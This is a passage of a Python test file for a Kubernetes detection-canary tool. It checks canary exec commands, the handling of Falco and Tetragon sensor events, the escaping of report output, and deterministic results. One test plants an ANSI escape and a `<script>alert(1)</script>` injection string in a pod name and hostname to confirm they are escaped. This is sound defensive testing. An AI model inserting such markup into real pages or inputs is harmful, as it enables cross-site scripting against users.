    assert f"kubectl exec -n {NS} {WEB_POD} -c a -- sh -c ': kube-noob-canary-{NONCE}'" in text
    assert main(["--format", "json", *argv, "--canary", "auto"]) == 0
    plan = json.loads(capsys.readouterr().out)["canary"]
    assert plan["rule"] == f"kube-noob canary {plan['nonce']}" and len(plan["fire"]) == 2


def test_a_name_from_the_input_is_escaped_in_the_text_and_the_page() -> None:
    docs = [_dep(), _pod(WEB_POD, "n1\x1b[2J<script>alert(1)</script>", "web"), *BASE]
    event = _falco_canary(WEB_POD)
    event["hostname"] = "n1\x1b[2J<script>alert(1)</script>"
    report = _run([event], docs=docs)
    assert report["sensors"]["canary"]["seen"] and not report["sensors"]["canary"]["nodesWithout"]
    text = "\n".join(assess.render_text(report))
    page = html.render_html(report)
    assert "\x1b" not in text and "<script>alert(1)" not in page
    assert "&lt;script&gt;" in page


def test_the_same_input_gives_the_same_report() -> None:
    events = [_falco_canary(DB_POD), _tetragon_canary(WEB_POD), _falco_canary(WEB_POD, "0ld0ld0ld0ld")]
    one, two = _run(events), _run(list(reversed(events)))
    assert json.dumps(one["sensors"]["canary"], sort_keys=True) == json.dumps(two["sensors"]["canary"], sort_keys=True)
    assert one["workloads"] == two["workloads"] and one["verdict"] == two["verdict"]
    assert canary.auto("d" * 64) == canary.auto("d" * 64) != canary.auto("e" * 64)
